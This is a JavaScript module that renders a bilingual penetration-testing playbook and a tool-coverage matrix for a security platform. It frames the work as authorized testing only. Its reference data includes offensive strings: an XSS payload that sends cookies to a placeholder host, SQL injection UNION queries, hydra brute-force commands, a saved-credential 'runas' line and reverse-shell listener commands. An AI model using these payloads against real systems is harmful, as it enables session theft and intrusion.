import { zh, esc, main, $, S } from "./shared.js";

/* ---------- Playbook: penetration-testing methodology map ----------
   A 7-phase attack chain (PTES spine, cross-referenced to NIST SP 800-115,
   Cyber Kill Chain and MITRE ATT&CK). Static reference content, bilingual via zh(). */
const PB_FW = [
  ["1 · Pre-engagement","1 · 前期交互","Pre-engagement","Planning","—","—"],
  ["2 · Recon (passive)","2 · 信息收集(被动)","Intelligence Gathering","Discovery","Reconnaissance","TA0043 Recon"],
  ["3 · Enumeration (active)","3 · 枚举与扫描(主动)","Intelligence Gathering","Discovery","Weaponization · Delivery","TA0043 · TA0007"],
  ["4 · Threat model & vuln analysis","4 · 威胁建模 & 漏洞分析","Threat Modeling · Vuln Analysis","Discovery","Exploitation (prep)","—"],
  ["5 · Exploitation","5 · 漏洞利用","Exploitation","Attack","Exploitation · Installation","TA0001 · TA0002"],
  ["6 · Post-exploitation","6 · 后渗透","Post-Exploitation","Attack","C2 · Actions on Objectives","TA0004·06·08·03·11"],
  ["7 · Reporting","7 · 报告","Reporting","Reporting","—","—"],
];
const PB_PHASES = [
  { n:"01", id:"pre", kind:"exec", en:"Pre-engagement", zh:"前期交互",
    subEn:"Scope · rules · authorization", subZh:"范围、规则、授权 —— 一切的前提",
    goalEn:"Before touching any system, lock down scope, rules of engagement and written authorization; set goals and the threat model. The gap your notes didn't cover — but authoritative process requires.",
    goalZh:"在接触任何系统之前,敲定测试范围、交战规则与书面授权,设定目标与威胁模型。这是笔记未覆盖、但权威流程不可或缺的一环。",
    tags:["PTES Pre-engagement","NIST Planning"],
    tasks:[
      {k:"1.1",en:"Scoping",zh:"范围界定",tools:["scope worksheet","asset list",{en:"IP/CIDR list",zh:"IP/CIDR 清单"}]},
      {k:"1.2",en:"Rules of Engagement",zh:"交战规则",tools:[{en:"RoE doc",zh:"RoE 文档"},{en:"test window",zh:"测试时间窗"},{en:"no-go list",zh:"禁测清单"}]},
      {k:"1.3",en:"Written authorization",zh:"书面授权",tools:[{en:"authorization letter",zh:"授权书"},{en:"contract / SOW",zh:"合同 / SOW"},{en:"emergency contact",zh:"应急联系人"}]},
      {k:"1.4",en:"Goals & threat model",zh:"目标与威胁建模",tools:[{en:"business goals",zh:"业务目标"},{en:"data classification",zh:"数据分级"},{en:"attacker profile",zh:"攻击者画像"}]},
    ]},
  { n:"02", id:"osint", kind:"recon", flag:"passive", en:"Information Gathering", zh:"信息收集",
    subEn:"Passive OSINT · no contact", subZh:"被动 OSINT · 不接触目标系统",
    goalEn:"Collect as much public information as possible without touching the target: domains, subdomains, certificates, tech stack, exposed assets and people.",
    goalZh:"在不直接触碰目标的前提下,尽可能多地收集公开信息:域名、子域、证书、技术栈、暴露资产与人员情报。",
    tags:["PTES Intelligence Gathering","NIST Discovery","ATT&CK TA0043 Recon"],
    tasks:[
      {k:"2.1",en:"WHOIS / DNS",zh:"WHOIS / DNS 情报",tools:["whois","nslookup","dig","dnsx","dnsrecon","DNSDumpster"],
        cmds:["whois tryhackme.com","dig tryhackme.com A / MX / TXT","nslookup -type=MX tryhackme.com 1.1.1.1"]},
      {k:"2.2",en:"Subdomain enum",zh:"子域枚举",tools:["crt.sh","subfinder","Sublist3r","theHarvester","amass"],
        cmds:["./sublist3r.py -d acmeitsupport.thm","crt.sh  # certificate transparency logs"]},
      {k:"2.3",en:"Search-engine dorking",zh:"搜索引擎 / Dorking",tools:["site:","inurl:","filetype:","intitle:","Wayback","GitHub"],
        cmds:["site:target.com filetype:pdf","inurl:admin  ·  intitle:admin"]},
      {k:"2.4",en:"Tech fingerprint",zh:"技术栈指纹",tools:["Wappalyzer","whatweb","httpx","BuiltWith"]},
      {k:"2.5",en:"Exposure & people",zh:"暴露资产 / 人员",tools:["Shodan","Censys","Maltego","theHarvester"]},
    ]},
  { n:"03", id:"enum", kind:"recon", flag:"active", en:"Enumeration & Scanning", zh:"枚举与扫描",
    subEn:"Active probing · hosts, ports, services, content", subZh:"主动探测 · 存活主机、端口、服务、内容",
    goalEn:"Actively interact with the target to find live hosts, open ports, running services/versions, hidden directories and virtual hosts — the attack-surface map.",
    goalZh:"主动与目标交互,发现存活主机、开放端口、运行服务与版本、隐藏目录与虚拟主机,为漏洞分析建立攻击面地图。",
    tags:["PTES Intelligence Gathering","NIST Discovery","ATT&CK TA0007 Discovery"],
    tasks:[
      {k:"3.1",en:"Host discovery",zh:"主机发现",tools:["nmap -sn","ping","traceroute","arp"],
        cmds:["nmap -sn 10.10.0.0/24  # ARP/ICMP/TCP/UDP","traceroute / tracert <target>"]},
      {k:"3.2",en:"Port scanning",zh:"端口扫描",tools:["nmap -sS","-sT","-sU","-sN/-sF/-sX","-sA/-sW","naabu","masscan"],
        cmds:["sudo nmap -sS $IP   # SYN (default)","sudo nmap -sU $IP   # UDP","sudo nmap -sN/-sF/-sX $IP  # stealth"]},
      {k:"3.3",en:"Service / OS detection",zh:"服务与 OS 识别",tools:["nmap -sV","-O","-A","whatweb","httpx"],
        cmds:["nmap -sV --version-light $IP","nmap -A $IP   # -sV -O -sC --traceroute"]},
      {k:"3.4",en:"Content discovery",zh:"内容发现",tools:["ffuf","katana","gau","gobuster","dirb","SecLists","favicon hash","sitemap.xml","curl -v"],
        cmds:["ffuf -w SecLists/... -u http://$IP/FUZZ","curl http://$IP -v   # Server / lang headers"]},
      {k:"3.5",en:"Virtual-host fuzzing",zh:"虚拟主机 VHost",tools:["ffuf -H Host:"],
        cmds:["ffuf -w namelist.txt -H \"Host: FUZZ.site.thm\" -u http://$IP -fs {size}"]},
      {k:"3.6",en:"Web vuln scan",zh:"Web 漏洞扫描",tools:["nuclei"]},
      {k:"3.7",en:"TLS / SSL review",zh:"TLS/SSL 核查",tools:["testssl.sh","tlsx"],
        cmds:["testssl.sh --fast host  # Heartbleed / weak ciphers / cert","tlsx -u host:443 -expired -self-signed -mismatched"]},
    ]},
  { n:"04", id:"vuln", kind:"exec", en:"Threat Modeling & Vuln Analysis", zh:"威胁建模 · 漏洞分析",
    subEn:"Map findings to attack paths, confirm vulns", subZh:"把发现映射成攻击路径,识别并确认漏洞",
    goalEn:"Rank the attack surface by threat value, classify root causes, confirm exploitability with automated + manual methods, and weigh risk with vuln intelligence.",
    goalZh:"将攻击面上的发现按威胁价值排序,分类漏洞成因,用自动化+手动手段确认其可利用性,并结合漏洞情报评估风险。",
    tags:["PTES Threat Modeling · Vuln Analysis","NIST Discovery","OWASP WSTG / API Top 10"],
    tasks:[
      {k:"4.1",en:"Vulnerability classes",zh:"漏洞成因归类",tools:["OS",{en:"Misconfiguration",zh:"配置错误"},{en:"Weak/default creds",zh:"弱口令/默认凭证"},{en:"App logic",zh:"应用逻辑"},{en:"Human factor",zh:"人因"}]},
      {k:"4.2",en:"Automated scanning",zh:"自动化漏扫",tools:["Nessus","OpenVAS","nuclei"]},
      {k:"4.3",en:"Manual proxy analysis",zh:"手动验证 / 代理",tools:["Burp Suite","Proxy","Repeater"]},
      {k:"4.4",en:"Vuln intel & scoring",zh:"漏洞情报 & 评分",tools:["NVD","Exploit-DB","searchsploit","CVSS","VPR"],
        cmds:["searchsploit apache 2.4","NVD / Exploit-DB  # check CVE & PoC"]},
      {k:"4.5",en:"OWASP mapping",zh:"OWASP 对照",tools:[{en:"WSTG 12 categories",zh:"WSTG 12 类"},"API Top 10","BOLA/IDOR","BUA",{en:"Broken func-level authz",zh:"功能级授权缺陷"}]},
    ]},
  { n:"05", id:"exploit", kind:"exec", flag:"active", en:"Exploitation", zh:"漏洞利用",
    subEn:"Gain a foothold (benign PoC first)", subZh:"利用已确认漏洞获取立足点(良性 PoC 优先)",
    goalEn:"Launch controlled exploitation of confirmed vulns to gain initial access. Prefer benign, reversible proofs-of-concept; record the exact payload, result and evidence.",
    goalZh:"对已确认的漏洞发起受控利用,取得初始访问 / foothold。优先使用良性、可回滚的概念验证,记录确切 payload、结果与证据。",
    tags:["PTES Exploitation","NIST Attack","ATT&CK TA0001 Initial Access · TA0002 Execution"],
    tasks:[
      {k:"5.1",en:"Auth bypass",zh:"认证绕过",tools:[{en:"ffuf (enum/brute)",zh:"ffuf (枚举/爆破)"},"Hydra","CrackStation",{en:"logic flaws",zh:"逻辑缺陷"}],
        cmds:["ffuf -w names.txt -d \"username=FUZZ...\" -mr \"already exists\"","hydra -l user -P wordlist.txt $IP service"]},
      {k:"5.2",en:"SQL injection",zh:"SQL 注入",tools:["sqlmap","Burp","UNION-based","Error-based"],
        cmds:["0 UNION SELECT 1,2,database()","UNION SELECT ...group_concat(table_name) FROM information_schema.tables"]},
      {k:"5.3",en:"Command injection",zh:"命令注入",tools:["commix","whoami/ls/dir","ping/sleep/timeout","nc","OS_Command_Payload_List"]},
      {k:"5.4",en:"XSS (Reflected/Stored/DOM/Blind)",zh:"跨站脚本 XSS",tools:["dalfox","XSS Hunter","polyglot payloads"],
        cmds:["<script>fetch('http://IP:PORT?c='+btoa(document.cookie))</script>"]},
      {k:"5.5",en:"File inclusion LFI/RFI",zh:"文件包含 LFI/RFI",tools:[{en:"../ traversal",zh:"../ 路径穿越"},"%00","php wrappers","php reverse shell"]},
      {k:"5.6",en:"SSRF · IDOR · Race",zh:"SSRF · IDOR · 竞争条件",tools:[{en:"Burp Repeater (parallel)",zh:"Burp Repeater (并行)"},{en:"param tampering",zh:"参数篡改"},{en:"id enumeration",zh:"id 遍历"}]},
      {k:"5.7",en:"Payloads & frameworks",zh:"载荷 & 利用框架",tools:["Metasploit","msfvenom","PayloadsAllTheThings","PentestMonkey"]},
    ]},
  { n:"06", id:"post", kind:"exec", flag:"active", en:"Post-Exploitation", zh:"后渗透",
    subEn:"Stabilize · escalate · creds · lateral · cleanup", subZh:"稳固 shell · 提权 · 凭证 · 横向 · 清理",
    goalEn:"Expand from the foothold: stabilize an interactive shell, escalate vertically/horizontally, harvest credentials, pivot into the network, then cover tracks. Spans several ATT&CK tactics.",
    goalZh:"在立足点之上扩大战果:稳定交互式 shell,纵向/横向提权,搜集凭证,枢纽转发到内网,最后清理痕迹。对应 ATT&CK 多个战术。",
    tags:["PTES Post-Exploitation","ATT&CK TA0004 PrivEsc","TA0006 Creds","TA0008 Lateral","TA0003 Persistence"],
    tasks:[
      {k:"6.1",en:"Shell stabilization",zh:"Shell 获取与稳定",tools:["netcat","socat","Python PTY","rlwrap","stty","Meterpreter"],
        cmds:["python3 -c 'import pty;pty.spawn(\"/bin/bash\")'","stty raw -echo; fg  ·  export TERM=xterm","socat OPENSSL-LISTEN:53,cert=x.pem,verify=0 ..."]},
      {k:"6.2",en:"Listeners & handlers",zh:"监听 / 处理器",tools:["nc -lvnp","socat","msf multi/handler"],
        cmds:["nc -lvnp PORT  ·  rlwrap nc -lvnp PORT","msf → multi/handler  # staged / Meterpreter"]},
      {k:"6.3",en:"Linux PrivEsc",zh:"Linux 提权",tools:["LinPEAS","SUID","sudo -l","cron","capabilities"]},
      {k:"6.4",en:"Windows PrivEsc",zh:"Windows 提权",tools:["WinPEAS","PrivescCheck","WES-NG","local_exploit_suggester"],
        cmds:["winpeas.exe > out.txt","wes.py systeminfo.txt  # offline / low-noise"]},
      {k:"6.5",en:"Credential hunting",zh:"Windows 凭证搜集",tools:["Unattend.xml","PowerShell history","cmdkey/runas","web.config","PuTTY reg","Scheduled Tasks","AlwaysInstallElevated","Mimikatz"],
        cmds:["cmdkey /list → runas /savecred /user:admin cmd","reg query HKCU\\...\\PuTTY\\Sessions /f Proxy /s"]},
      {k:"6.6",en:"Lateral · pivot · cleanup",zh:"横向移动 / 枢纽 · 清理",tools:["pivoting",{en:"port forwarding",zh:"端口转发"},"covering tracks"]},
    ]},
  { n:"07", id:"report", kind:"exec", en:"Reporting", zh:"报告",
    subEn:"Deliver actionable findings & fixes", subZh:"交付可执行的发现与修复建议",
    goalEn:"Turn the whole engagement into something the client can act on: risk-ranked findings, reproducible evidence, prioritized remediation, and a retest where needed.",
    goalZh:"把整个过程转化为客户能行动的成果:按风险排序的发现、可复现证据、分优先级的修复建议,必要时复测验证。",
    tags:["PTES Reporting","NIST Reporting"],
    tasks:[
      {k:"7.1",en:"Findings & evidence",zh:"发现归档 & 证据",tools:[{en:"PoC screenshots",zh:"PoC 截图"},{en:"request/response capture",zh:"请求/响应留存"},{en:"repro steps",zh:"复现步骤"}]},
      {k:"7.2",en:"Risk rating",zh:"风险评级",tools:["CVSS",{en:"business impact",zh:"业务影响"},{en:"likelihood × impact",zh:"可能性×影响"}]},
      {k:"7.3",en:"Remediation",zh:"修复建议",tools:["Prepared Statements",{en:"input validation",zh:"输入校验"},"WAF",{en:"timely patching",zh:"及时打补丁"},{en:"least privilege",zh:"最小权限"}]},
      {k:"7.4",en:"Report & retest",zh:"报告撰写 & 复测",tools:["SysReptor","Dradis","Serpico",{en:"template",zh:"模板"},"Retest"]},
    ]},
];

/* ---------- Tool coverage: every tool in this methodology, and whether
   Dagger-AI integrates it — with the reason when it doesn't. [phase, name,
   status, en-note, zh-note]. status: in=integrated · cov=covered by another
   integrated tool · cand=candidate (could add next) · no=not integrated. */
const PB_TOOLS = [
  ["pre","Scoping · RoE · authorization","no","Process, not a binary — enforced by the platform's authorization gate (no campaign runs without an authorization note).","流程而非工具 —— 由平台的授权门禁强制：没有授权说明就无法发起战役。"],

  ["osint","subfinder","in","Sidecar — passive subdomain enumeration.","sidecar —— 被动子域枚举。"],
  ["osint","theHarvester","in","Sidecar — emails & subdomains from crt.sh / otx / bing…","sidecar —— 从 crt.sh / otx / bing 等聚合邮箱与子域。"],
  ["osint","dnsx","in","Sidecar — DNS resolution & records.","sidecar —— DNS 解析与记录。"],
  ["osint","gau","in","Sidecar — historical URL discovery.","sidecar —— 历史 URL 发现。"],
  ["osint","crt.sh (CT logs)","cov","Covered — queried through theHarvester's crtsh source.","已覆盖 —— 经 theHarvester 的 crtsh 源查询。"],
  ["osint","Wappalyzer / BuiltWith","cov","Covered — whatweb + httpx tech detection.","已覆盖 —— whatweb + httpx 技术识别。"],
  ["osint","amass","cand","Candidate — deeper subdomain/asset mapping; a natural next addition.","候选 —— 更深的子域/资产测绘；适合作为下一个补充。"],
  ["osint","Shodan / Censys","no","Needs a paid API key; an external data source rather than an active tool.","需付费 API key；属外部数据源而非主动工具。"],
  ["osint","Maltego","no","GUI, analyst-driven graph analysis — not automatable headless.","图形化、依赖分析师的图谱分析 —— 无法无头自动化。"],
  ["osint","Search-engine dorking","no","Manual query craft; no stable API to drive.","人工构造查询；没有稳定 API 可驱动。"],

  ["enum","nmap","in","Sidecar — ports + service/version detection.","sidecar —— 端口 + 服务/版本识别。"],
  ["enum","naabu","in","Sidecar — fast top-1000 TCP port discovery. (added this round)","sidecar —— 快速 top-1000 TCP 端口发现。（本次新增）"],
  ["enum","httpx","in","Sidecar — web probe / tech detect.","sidecar —— Web 探测 / 技术识别。"],
  ["enum","ffuf","in","Sidecar — content & virtual-host discovery.","sidecar —— 内容与虚拟主机发现。"],
  ["enum","katana","in","Sidecar — crawl / URL discovery.","sidecar —— 爬取 / URL 发现。"],
  ["enum","wafw00f","in","Sidecar — WAF detection.","sidecar —— WAF 检测。"],
  ["enum","nikto","cov","Covered — nuclei templates handle web-server misconfigs (nikto dropped: noisy/dated).","已覆盖 —— 由 nuclei 模板处理 Web 服务器配置问题（nikto 已移除：噪声大且陈旧）。"],
  ["enum","masscan","cov","Covered — naabu provides the fast port sweep.","已覆盖 —— naabu 提供快速端口扫描。"],
  ["enum","gobuster / dirb","cov","Covered — ffuf handles content discovery.","已覆盖 —— 由 ffuf 负责内容发现。"],

  ["analysis","nuclei","in","Sidecar — templated CVE / misconfig scan.","sidecar —— 模板化 CVE / 配置扫描。"],
  ["analysis","searchsploit","in","Sidecar — Exploit-DB intel from detected product/versions. (added this round)","sidecar —— 由识别到的产品/版本查 Exploit-DB。（本次新增）"],
  ["analysis","tlsx","in","Sidecar — TLS fingerprint & certificate hygiene. (added this round)","sidecar —— TLS 指纹与证书核查。（本次新增）"],
  ["analysis","testssl.sh","in","Sidecar — TLS protocol/cipher & known TLS vulns (sslscan dropped: redundant).","sidecar —— TLS 协议/套件与已知 TLS 漏洞（sslscan 已移除：冗余）。"],
  ["analysis","wpscan","in","Sidecar — WordPress core/plugin/theme vulns.","sidecar —— WordPress 核心/插件/主题漏洞。"],
  ["analysis","arjun","in","Sidecar — hidden-parameter discovery.","sidecar —— 隐藏参数发现。"],
  ["analysis","git / secret scan","in","Sidecar — exposed .git → git-dumper + gitleaks/trufflehog.","sidecar —— 暴露 .git → git-dumper + gitleaks/trufflehog。"],
  ["analysis","Nessus","no","Commercial, licensed, heavyweight appliance.","商业授权、重型设备。"],
  ["analysis","OpenVAS","no","Heavyweight deployment; against the lightweight self-hosted model.","部署重；不符合轻量自托管模型。"],
  ["analysis","Burp Suite","no","Interactive proxy, analyst-driven; not headless-automatable.","交互式代理、依赖人工；无法无头自动化。"],

  ["exploit","Built-in web probes","in","In-process OWASP probes (SQLi / cmdi / SSRF / XSS / IDOR…).","进程内 OWASP 探针（SQLi / 命令注入 / SSRF / XSS / IDOR…）。"],
  ["exploit","sqlmap","in","Sidecar — SQL-injection validation.","sidecar —— SQL 注入验证。"],
  ["exploit","dalfox","in","Sidecar — XSS validation.","sidecar —— XSS 验证。"],
  ["exploit","commix","in","Sidecar — command-injection validation.","sidecar —— 命令注入验证。"],
  ["exploit","OWASP ZAP","in","Sidecar — automated DAST.","sidecar —— 自动化 DAST。"],
  ["exploit","Hydra / medusa","cand","Candidate — credential brute-forcing; noisy & higher-risk, planned behind an explicit opt-in.","候选 —— 认证爆破；噪声大、风险高，计划做成显式开关。"],
  ["exploit","Metasploit / msfvenom","no","Weaponized exploitation framework; by design the platform stops at a benign PoC → foothold, not weaponized payloads.","武器化利用框架；平台按设计只做良性 PoC 到立足点，不做武器化载荷。"],
  ["exploit","CrackStation / online crackers","no","External online service.","外部在线服务。"],

  ["post","LinPEAS / WinPEAS","no","Needs an interactive shell on a compromised host — beyond the PoC-to-foothold scope.","需在已拿下的主机上有交互式 shell —— 超出 PoC-到-立足点 的范围。"],
  ["post","Mimikatz","no","Post-compromise credential theft; out of scope.","拿下后的凭证窃取；范围外。"],
  ["post","Pivoting / C2","no","The platform does not establish persistent command-and-control.","平台不建立持久 C2。"],

  ["report","SysReptor / Dradis / Serpico","cov","Covered — the platform generates its own risk-ranked report.","已覆盖 —— 平台自带按风险排序的报告生成。"],
];

const PB_TOOL_PHASES = [
  ["pre","Pre-engagement","前期交互"], ["osint","Recon (OSINT)","信息收集"],
  ["enum","Enumeration","枚举与扫描"], ["analysis","Vuln analysis","漏洞分析"],
  ["exploit","Exploitation","漏洞利用"], ["post","Post-exploitation","后渗透"],
  ["report","Reporting","报告"],
];
const PB_TOOL_ST = {
  in:   {cls:"ok",   en:"Integrated",     zh:"已集成"},
  cov:  {cls:"ok",   en:"Covered",        zh:"已覆盖"},
  cand: {cls:"cand", en:"Candidate",      zh:"候选"},
  no:   {cls:"no",   en:"Not integrated", zh:"未集成"},
};

function pbToolsHTML(){
  const nIn = PB_TOOLS.filter(t=>t[2]==="in"||t[2]==="cov").length;
  const legend = Object.entries(PB_TOOL_ST).map(([k,v])=>
    `<span><span class="pb-st ${v.cls}">${zh()?v.zh:v.en}</span></span>`).join("");
  const groups = PB_TOOL_PHASES.map(([pid,pen,pzh])=>{
    const rows = PB_TOOLS.filter(t=>t[0]===pid).map(([_,name,st,en,zhn])=>{
      const s = PB_TOOL_ST[st];
      return `<div class="pb-cov-row">
        <span class="pb-st ${s.cls}">${zh()?s.zh:s.en}</span>
        <span class="pb-cov-name">${esc(name)}</span>
        <span class="pb-cov-note">${esc(zh()?zhn:en)}</span></div>`;
    }).join("");
    return rows ? `<div class="pb-cov-g"><h3>${esc(zh()?pzh:pen)}</h3>${rows}</div>` : "";
  }).join("");
  const title = zh()?"工具覆盖矩阵":"Tool coverage";
  const lead = zh()
    ? `本图谱涉及的全部工具及其在 Dagger-AI 的集成状态：已集成 / 已覆盖 ${nIn} 项，其余标注未集成的原因。`
    : `Every tool in this methodology and its status in Dagger-AI: ${nIn} integrated or covered, the rest annotated with why not.`;
  return `<div class="pb-cov">
    <h2>${title}</h2><p class="lead2">${lead}</p>
    <div class="pb-cov-legend">${legend}</div>
    ${groups}</div>`;
}

function pbTaskHTML(tk){
  const title = zh() ? tk.zh : tk.en, sub = zh() ? tk.en : tk.zh;
  const tools = (tk.tools||[]).map(x=>{
    const label = (typeof x === "string") ? x : (zh() ? x.zh : x.en);
    return `<span class="pb-tool">${esc(label)}</span>`;
  }).join("");
  const cmds = (tk.cmds||[]).map(c=>`<div class="pb-cmd">${esc(c)}</div>`).join("");
  return `<div class="pb-task">
    <h4><span class="pb-k">${tk.k}</span><span>${esc(title)}</span></h4>
    <div class="pb-te">${esc(sub)}</div>
    <div class="pb-tools">${tools}</div>
    ${cmds ? `<div class="pb-cmds">${cmds}</div>` : ""}
  </div>`;
}

function pbPhaseHTML(p){
  const flag = p.flag==="passive" ? `<span class="pb-flag ok">${zh()?"● 被动 Passive":"● Passive"}</span>`
             : p.flag==="active" ? `<span class="pb-flag warn">${zh()?"● 主动 Active":"● Active"}</span>` : "";
  const tags = p.tags.map(t=>`<span class="pb-chip">${esc(t)}</span>`).join("") + flag;
  return `<div class="pb-phase ${p.kind==="recon"?"recon":""}" id="pb-${p.id}">
    <div class="pb-node">${p.n}</div>
    <div class="pb-card">
      <div class="pb-head" role="button" tabindex="0" aria-expanded="true">
        <div class="pb-tt">
          <div class="pb-en">${esc(zh()?p.zh:p.en)} <span class="pb-en-sub">${esc(zh()?p.en:p.zh)}</span></div>
          <div class="pb-sub">${esc(zh()?p.subZh:p.subEn)}</div>
          <div class="pb-goal">${esc(zh()?p.goalZh:p.goalEn)}</div>
          <div class="pb-tags">${tags}</div>
        </div>
        <svg class="pb-chev" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M6 9l6 6 6-6"/></svg>
      </div>
      <div class="pb-body"><div class="pb-tasks">${p.tasks.map(pbTaskHTML).join("")}</div></div>
    </div>
  </div>`;
}
function viewPlaybook(){
  const title = zh() ? "渗透测试流程图谱" : "Penetration-Testing Playbook";
  const lead = zh()
    ? "一条端到端攻击链:7 阶段 · 每阶段的任务 · 每个任务的工具与命令。骨架以 PTES 为主干,对照 NIST SP 800-115 / Cyber Kill Chain / MITRE ATT&CK。"
    : "An end-to-end attack chain: 7 phases, each phase's tasks, and the tools & commands per task. PTES spine, cross-referenced to NIST SP 800-115 / Cyber Kill Chain / MITRE ATT&CK.";
  const authz = zh()
    ? "仅限授权测试。任何阶段开始前须有书面授权与明确范围;每次利用优先采用良性、可回滚的 PoC。"
    : "Authorized testing only. Every phase needs written authorization and a defined scope; prefer benign, reversible PoCs for any exploitation.";
  const colMap = zh()?"阶段":"Phase", colK=zh()?"本图谱":"This map";
  const fwHead = `<tr><th>${colK}</th><th>PTES</th><th>NIST 800-115</th><th>Kill Chain</th><th>MITRE ATT&amp;CK</th></tr>`;
  const fwRows = PB_FW.map(r=>`<tr><th>${esc(zh()?r[1]:r[0])}</th><td>${esc(r[2])}</td><td>${esc(r[3])}</td><td>${esc(r[4])}</td><td class="pb-src">${esc(r[5])}</td></tr>`).join("");
  main().innerHTML = `
    <h1>${title}</h1><p class="lead">${lead}</p>
    <div class="pb-authz">
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 2 4 6v6c0 5 3.5 8 8 10 4.5-2 8-5 8-10V6z"/><path d="M9 12l2 2 4-4"/></svg>
      <span>${authz}</span></div>
    <div class="pb-toolbar">
      <span class="pb-toolbar-h">${zh()?"跨框架阶段对照":"Framework alignment"}</span>
      <div class="pb-toolbar-btns">
        <button class="btn-ghost" id="pb-toggle">${zh()?"全部折叠 / 展开":"Collapse / expand all"}</button>
        <button class="btn-ghost" id="pb-export">${zh()?"导出 PDF":"Export PDF"}</button>
      </div>
    </div>
    <div class="panel pb-align"><div class="pb-align-scroll"><table class="pb-fw"><thead>${fwHead}</thead><tbody>${fwRows}</tbody></table></div></div>
    <div class="pb-spine">${PB_PHASES.map(pbPhaseHTML).join("")}</div>
    ${pbToolsHTML()}`;

  const togglePhase = ph => { const c = ph.classList.toggle("collapsed");
    ph.querySelector(".pb-head").setAttribute("aria-expanded", String(!c)); };
  main().querySelectorAll(".pb-head").forEach(h=>{
    h.addEventListener("click", ()=>togglePhase(h.closest(".pb-phase")));
    h.addEventListener("keydown", e=>{ if(e.key==="Enter"||e.key===" "){ e.preventDefault(); togglePhase(h.closest(".pb-phase")); }});
  });
  let allCol = false;
  $("#pb-toggle").onclick = ()=>{ allCol=!allCol; main().querySelectorAll(".pb-phase").forEach(ph=>{
    ph.classList.toggle("collapsed", allCol); ph.querySelector(".pb-head").setAttribute("aria-expanded", String(!allCol)); }); };

  // Export to PDF: expand every phase (so nothing is clipped), then hand off to
  // the browser's print dialog → "Save as PDF". Print CSS hides the app chrome.
  const expandAll = () => main().querySelectorAll(".pb-phase").forEach(ph=>{
    ph.classList.remove("collapsed"); ph.querySelector(".pb-head").setAttribute("aria-expanded", "true"); });
  $("#pb-export").onclick = ()=>{ allCol=false; expandAll(); setTimeout(()=>window.print(), 60); };
  window.onbeforeprint = ()=>{ if (S.view === "playbook") expandAll(); };
}

export { viewPlaybook };
